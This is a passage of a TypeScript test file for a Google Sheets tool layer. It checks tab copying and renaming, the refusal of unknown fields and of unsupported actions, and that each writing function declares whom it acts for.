  assert.deepEqual(same.changes[0]?.body, { destinationSpreadsheetId: ID });
  const other = await asked(untyped(copyTab), {
    ...at,
    destination_spreadsheet_id: "other",
  });
  assert.match(String(other.failure), /use google-sheets::tabs::copy-any/u);
  assert.equal(other.sent.length, 0);
});

test("a renamed tab's old title comes back in the answer", async () => {
  const { result } = await asked(renameTab, {
    sheet_id: 0,
    spreadsheet_id: ID,
    title: "Spending",
  });
  assert.ok(result._tag === "Success");
  assert.deepEqual(result.success, {
    before: { title: "Costs" },
    sheet_id: 0,
    title: "Spending",
  });
});

test("a field a function does not take is refused without repeating it", async () => {
  for (const [contract, input] of [
    [appendValues, { range: "Costs", rows: [["a"]], spreadsheet_id: ID }],
    [importSpreadsheet, { base64: "YQ==", content_type: "text/csv" }],
  ] as const) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await asked(untyped(contract), {
      ...input,
      notify: true,
    });
    assert.match(String(failure), /it takes no field …/u);
    assert.equal(sent.length, 0);
  }
});

test("what cannot act yet refuses though the person allowed it, and sends nothing", async () => {
  for (const { failure, sent } of [
    await asked(installAddOn, { add_on: "Mailer", spreadsheet_id: ID }),
    await asked(setNotifications, {
      on: "changes",
      spreadsheet_id: ID,
      when: "daily",
    }),
  ]) {
    assert.ok(failure instanceof NotOffered);
    assert.match(failure.reason, /Google's APIs do not/u);
    assert.equal(sent.length, 0);
  }
});

test("each function says whom it acts for", () => {
  assert.deepEqual(
    handlers.flatMap(({ spec }) =>
      spec.readOnly === true || spec.onBehalf !== undefined ? [] : [spec.id]
    ),
    []
  );
});
